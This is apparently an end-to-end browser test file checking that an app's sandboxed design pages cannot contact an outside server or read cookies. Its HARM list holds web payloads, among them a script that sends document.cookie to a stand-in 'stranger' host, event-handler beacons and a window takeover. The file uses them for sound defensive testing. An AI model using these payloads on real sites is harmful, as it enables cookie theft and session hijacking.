// A page that wants to do harm, shown as Corpo shows the pages of the Designer: from the second address, in a frame of the
// signed-in app, in a real browser. It is put into the data folder by hand, because save_direction would never take it.
import { createHash } from 'node:crypto'
import { writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'
import type { Page } from '@playwright/test'
import type { PageLinkAnswer } from '../../server/src/api-types.ts'
import { expect, signIn, test as base, untilState } from './support/test.ts'

/** A stranger's server. It writes down every request that reaches it. */
interface Stranger { origin: string; heard: string[]; pages: Map<string, string>; server: Server }
const test = base.extend<{ stranger: Stranger }>({
  stranger: async ({}, use) => {
    const s: Stranger = { origin: '', heard: [], pages: new Map(), server: createServer((req, res) => {
      const page = s.pages.get(req.url ?? '')
      if (page !== undefined) return void res.writeHead(200, { 'content-type': 'text/html' }).end(page)
      // Only the browser itself asks for that, for the tab of the test.
      if (req.url !== '/favicon.ico') s.heard.push(`${req.method} ${req.url}`)
      res.writeHead(200, { 'content-type': 'text/css', 'access-control-allow-origin': '*' }).end('')
    }) }
    await new Promise<void>(done => s.server.listen(0, '127.0.0.1', done))
    s.origin = `http://127.0.0.1:${(s.server.address() as AddressInfo).port}`
    await use(s)
    s.server.closeAllConnections()
    s.server.close()
  },
  // These pages break the rules on purpose, and the browser says so in the console.
  trouble: async ({}, use) => { await use({ rules: [], errors: [], elsewhere: [], network: [] }) },
})

const Database = createRequire(new URL('../../server/package.json', import.meta.url))('better-sqlite3') as new (path: string) => { prepare(sql: string): { run(...args: unknown[]): void; get(...args: unknown[]): unknown }; close(): void }

let made = 0
/** Saves the page as a direction of the first task. Returns the id of its version. */
function plant(dir: string, html: string): string {
  const id = `planted-${++made}`
  const content = Buffer.from(html)
  const sha = createHash('sha256').update(content).digest('hex')
  writeFileSync(join(dir, 'files', sha), content)
  const db = new Database(join(dir, 'corpo.db'))
  try {
    const run = db.prepare('select r.id run, r.task_id task, t.project_id project from run r join task t on t.id=r.task_id limit 1').get() as { run: string; task: string; project: string }
    db.prepare('insert into file(id,project_id,path) values(?,?,?)').run(`file-${id}`, run.project, `design/${id}.html`)
    db.prepare('insert into file_version(id,file_id,version,sha256,size,task_id,run_id,created_at) values(?,?,1,?,?,?,?,1)').run(id, `file-${id}`, sha, content.length, run.task, run.run)
    db.prepare(`insert into direction(file_version_id,task_id,letter,name,line) values(?,?,'A','x','x')`).run(id, run.task)
  } finally { db.close() }
  return id
}
const linkTo = async (page: Page, id: string) => await (await page.request.get(`/api/pages/${id}`)).json() as PageLinkAnswer

/** Each one tries to reach the stranger in its own way. `click` presses what a visitor could press. */
const HARM: [name: string, html: (o: string) => string, click?: true][] = [
  ['a script', o => `<script>fetch('${o}/script?c=' + encodeURIComponent(document.cookie)); new Image().src='${o}/image?c=' + document.cookie</script>`],
  ['an event attribute', o => `<img src="data:x" onerror="new Image().src='${o}/event'">`],
  ['an outside picture', o => `<img src="${o}/picture.png">`],
  ['an outside style and font', o => `<link rel="stylesheet" href="${o}/style.css"><style>@import "${o}/import.css"; @font-face{font-family:x;src:url(${o}/font.woff)} body{font-family:x;background:url(${o}/background.png)}</style>text`],
  ['a form', o => `<form action="${o}/form" method="get"><input name="a" value="b"><button id="go">Send</button></form>`, true],
  ['a refresh', o => `<meta http-equiv="refresh" content="0;url=${o}/refresh">`],
  ['a frame of its own', o => `<iframe src="${o}/frame"></iframe><object data="${o}/object"></object><embed src="${o}/embed">`],
  ['a link that leaves', o => `<a id="go" href="${o}/link">Go</a>`, true],
  ['a link for the whole window', o => `<a id="go" target="_top" href="${o}/top">Go</a>`, true],
  ['a link for a new window', o => `<a id="go" target="_blank" href="${o}/blank">Go</a>`, true],
  ['a script that takes over the window', o => `<script>top.location='${o}/takeover'</script>`],
]
const whole = (inside: string) => `<!doctype html><html><head><title>x</title></head><body><h1 id="seen">Page</h1>${inside}</body></html>`

async function show(page: Page, url: string): Promise<void> {
  await page.evaluate(async src => {
    document.querySelector('#test-frame')?.remove()
    const frame = Object.assign(document.createElement('iframe'), { id: 'test-frame', src })
    frame.style.cssText = 'position:fixed;inset:0;width:600px;height:400px;z-index:9999;background:white'
    await new Promise(done => { frame.onload = done; document.body.append(frame) })
  }, url)
}

/** Another tab of the same browser goes to the same server, one page after the other. What the hostile page started is there before. */
async function settle(tab: Page, s: Stranger): Promise<void> {
  for (let i = 0; i < 4; i++) {
    const mark = `/mark-${++made}`
    s.pages.set(mark, whole('<link rel="icon" href="data:,">'))
    await tab.goto(s.origin + mark)
  }
}

test('a hostile page reaches nobody, and the same page without the headers does', async ({ page, site, stranger, context }) => {
  test.setTimeout(180_000)
  await signIn(page, site)
  await untilState(page, 'Compare landing page tools', 'done')
  const home = page.url()
  const cookies = await context.cookies()
  expect(cookies.map(c => c.name)).toEqual(['corpo'])

  const tab = await context.newPage()
  for (const [name, html, click] of HARM) {
    const { url } = await linkTo(page, plant(site.dir, whole(html(stranger.origin))))
    await show(page, url)
    const frame = page.frameLocator('#test-frame')
    await expect(frame.locator('#seen'), name).toBeVisible()
    if (click) await frame.locator('#go').click()
    await settle(tab, stranger)
    expect(stranger.heard, name).toEqual([])
    expect(page.url(), name).toBe(home)
    expect(context.pages(), name).toHaveLength(2)
  }
  // The positive control: the same pages in the same kind of frame, but as an ordinary server would send them.
  const plain = tab
  for (const [i, [name, html, click]] of HARM.entries()) {
    stranger.pages.set('/outer', `<!doctype html><title>x</title><iframe id="test-frame" src="/plain-${i}"></iframe>`)
    stranger.pages.set(`/plain-${i}`, whole(html(stranger.origin)))
    stranger.heard.length = 0
    await plain.goto(`${stranger.origin}/outer`)
    if (click) await plain.frameLocator('#test-frame').locator('#go').click()
    await expect.poll(() => stranger.heard.length, { message: `the control for ${name}` }).toBeGreaterThan(0)
  }
})

test('no page of another address can hold it, and it never gets or sets a cookie', async ({ page, site, stranger, context }) => {
  await signIn(page, site)
  await untilState(page, 'Compare landing page tools', 'done')
  const { url } = await linkTo(page, plant(site.dir, whole('')))
  const res = await page.request.get(url)
  expect([res.status(), res.headers()['set-cookie']]).toEqual([200, undefined])
  await show(page, url)
  await expect(page.frameLocator('#test-frame').locator('#seen')).toBeVisible()

  stranger.pages.set('/holds', `<!doctype html><title>x</title><iframe id="test-frame" src="${url}"></iframe>`)
  const other = await context.newPage()
  await other.goto(`${stranger.origin}/holds`)
  await expect(other.frameLocator('#test-frame').locator('#seen')).toHaveCount(0)

  // The app shows no other address in a frame.
  stranger.pages.set('/foreign', whole(''))
  await show(page, `${stranger.origin}/foreign`)
  await expect(page.frameLocator('#test-frame').locator('#seen')).toHaveCount(0)
  // A changed link shows the refusal and not the page.
  expect((await page.request.get(url.replace(/sign=.{4}/, 'sign=AAAA'))).status()).toBe(403)
  expect((await page.request.get(url.split('?')[0]!)).status()).toBe(403)
})
